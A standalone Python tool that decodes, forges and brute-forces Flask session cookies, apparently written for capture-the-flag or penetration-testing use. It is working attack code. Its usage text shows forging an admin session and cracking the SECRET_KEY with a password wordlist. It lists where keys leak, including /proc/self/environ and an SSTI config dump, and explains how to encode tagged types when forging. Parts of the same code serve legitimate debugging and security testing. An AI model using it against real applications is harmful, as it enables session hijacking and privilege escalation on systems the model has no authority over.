#!/usr/bin/env python3
"""Flask session cookies without flask-unsign. Stdlib only.

    python3 flask_session.py decode <cookie>
    python3 flask_session.py sign   '{"user":"admin","is_admin":true}' -k SECRET
    python3 flask_session.py crack  <cookie> -w ~/SecLists/Passwords/Common-Credentials/10k-most-common.txt
    python3 flask_session.py verify <cookie> -k SECRET

Format: base64url(json) [prefixed with '.' when zlib-compressed] . base64url(timestamp) . base64url(HMAC-SHA1)
Key derivation: HMAC-SHA1(secret, salt="cookie-session"). Default Flask settings assumed.
Where SECRET_KEY leaks: source, .env, /proc/self/environ, config dump via SSTI ({{config}}), debug page.
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys
import time
import zlib

SALT = b"cookie-session"


def b64d(s):
    if isinstance(s, str):
        s = s.encode()
    return base64.urlsafe_b64decode(s + b"=" * (-len(s) % 4))


def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")


def decode(cookie):
    payload = cookie.split(".")[1] if cookie.startswith(".") else cookie.split(".")[0]
    raw = b64d(payload)
    if cookie.startswith("."):
        raw = zlib.decompress(raw)
    return json.loads(raw)


def _sig(secret, value):
    key = hmac.new(secret, SALT, hashlib.sha1).digest()
    return b64e(hmac.new(key, value, hashlib.sha1).digest())


def sign(data, secret, ts=None, compress=False):
    if isinstance(secret, str):
        secret = secret.encode()
    raw = json.dumps(data, separators=(",", ":")).encode()
    payload = b"." + b64e(zlib.compress(raw)) if compress else b64e(raw)
    stamp = b64e(int(ts if ts is not None else time.time()).to_bytes(8, "big").lstrip(b"\0"))
    value = payload + b"." + stamp
    return (value + b"." + _sig(secret, value)).decode()


def verify(cookie, secret):
    if isinstance(secret, str):
        secret = secret.encode()
    value, _, sig = cookie.encode().rpartition(b".")
    return hmac.compare_digest(_sig(secret, value), sig)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["decode", "sign", "crack", "verify"])
    ap.add_argument("value")
    ap.add_argument("-k", "--key")
    ap.add_argument("-w", "--wordlist")
    a = ap.parse_args()
    if a.mode == "decode":
        print(json.dumps(decode(a.value), indent=2))
    elif a.mode == "sign":
        print(sign(json.loads(a.value), a.key))
    elif a.mode == "verify":
        print(verify(a.value, a.key))
    elif a.mode == "crack":
        with open(a.wordlist, "rb") as f:
            for line in f:
                w = line.rstrip(b"\r\n")
                if verify(a.value, w):
                    print("SECRET_KEY:", w.decode(errors="replace"))
                    return
        print("not found", file=sys.stderr)


# Special types Flask tags inside the JSON (write them like this when forging):
#   tuple  {" t": [1, 2]}      bytes  {" b": "<base64>"}     Markup {" m": "<b>x</b>"}
#   UUID   {" u": "<hex>"}     datetime {" d": "Thu, 01 Jan 1970 00:00:00 GMT"}
if __name__ == "__main__":
    main()
